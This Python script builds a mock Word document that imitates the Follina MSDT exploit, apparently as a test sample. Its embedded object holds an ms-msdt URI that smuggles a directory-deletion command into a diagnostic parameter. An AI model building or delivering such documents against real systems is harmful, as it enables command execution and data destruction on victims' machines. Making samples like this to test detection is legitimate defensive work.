import zipfile
import os
import shutil
import uuid

os.makedirs('scratch/follina2', exist_ok=True)
with open('scratch/follina2/[Content_Types].xml', 'w') as f:
    f.write('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/><Override PartName="/word/embeddings/oleObject1.bin" ContentType="application/vnd.openxmlformats-officedocument.oleObject"/></Types>')

os.makedirs('scratch/follina2/_rels', exist_ok=True)
with open('scratch/follina2/_rels/.rels', 'w') as f:
    f.write('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>')

os.makedirs('scratch/follina2/word', exist_ok=True)
os.makedirs('scratch/follina2/word/_rels', exist_ok=True)
os.makedirs('scratch/follina2/word/embeddings', exist_ok=True)

with open('scratch/follina2/word/document.xml', 'w') as f:
    f.write(f'<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body><w:p><w:r><w:t>Follina Exploit Test {uuid.uuid4()}</w:t></w:r></w:p></w:body></w:document>')

with open('scratch/follina2/word/_rels/document.xml.rels', 'w') as f:
    f.write('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">\n  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="embeddings/oleObject1.bin" TargetMode="Internal"/>\n</Relationships>')

with open('scratch/follina2/word/embeddings/oleObject1.bin', 'wb') as f:
    f.write(b'<script>window.location.href="ms-msdt:/id PCWDiagnostic /skip force /param \\"IT_RebrowseForFile=?;&amp;rmdir /q /s c:\\\\windows\\\\temp\\\\;\\""</script>' * 10)

with zipfile.ZipFile('scratch/follina_mock2.docx', 'w') as zf:
    for root, dirs, files in os.walk('scratch/follina2'):
        for file in files:
            file_path = os.path.join(root, file)
            arcname = os.path.relpath(file_path, 'scratch/follina2')
            zf.write(file_path, arcname)

shutil.rmtree('scratch/follina2')
print('Created scratch/follina_mock2.docx')
